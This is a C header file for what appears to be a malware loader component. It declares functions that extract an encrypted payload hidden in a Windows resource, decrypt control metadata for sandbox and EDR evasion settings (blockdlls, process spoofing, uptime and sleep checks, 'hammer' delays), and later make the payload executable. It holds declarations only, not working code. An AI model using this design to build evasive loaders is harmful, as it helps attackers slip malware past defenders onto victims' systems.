#pragma once

#include <Windows.h>
#include "..\Engine\PayloadFormat.h"

#ifdef __cplusplus
extern "C" {
#endif

/* =========================================================================
 *  Payload.h - v2 resource reader
 *
 *  Resource layout:
 *    entropy_encoded(control_record || payload_record) || PAYLOAD_FOOTER
 *    (+ optional UpdateResource padding up to 128 bytes after the footer)
 *
 *  GetPayloadFromResource():
 *    - locates the v2 footer in the RT_RCDATA entry;
 *    - entropy-decodes both records;
 *    - authenticates/decrypts control_record immediately (metadata needed by
 *      evasion/blockdlls before the payload stage);
 *    - returns a private copy of payload_record still encrypted.  The later
 *      OPSEC phase calls PayloadFormat_OpenPayload() to verify its tag before
 *      making the payload executable.
 * ========================================================================= */

BOOL GetPayloadFromResource(PBYTE*  ppPayloadCipher,
                            PDWORD  pdwPayloadCipherSize,
                            PDWORD  pdwMutatedStubSize,
                            PDWORD  pdwOriginalDecompressedSize,
                            PAYLOAD_FOOTER* pFooter,
                            BYTE    dll_indices[3],
                            DWORD*  pdwExportHash,
                            LPCSTR* ppExportArg,
                            LPCSTR* ppSpoofExe,
                            LPCSTR* ppSemaphoreName,
                            DWORD*  pdwSleepFwdMs,
                            DWORD*  pdwUptimeMin,
                            DWORD*  pdwHammerMs,
                            DWORD*  pdwOpsecFlags,
                            PDWORD  pdwError);

BOOL DecompressPayload(const BYTE* inBuffer, ULONG inSize, BYTE** outBuffer, ULONG outExpectedSize);

#ifdef __cplusplus
}
#endif
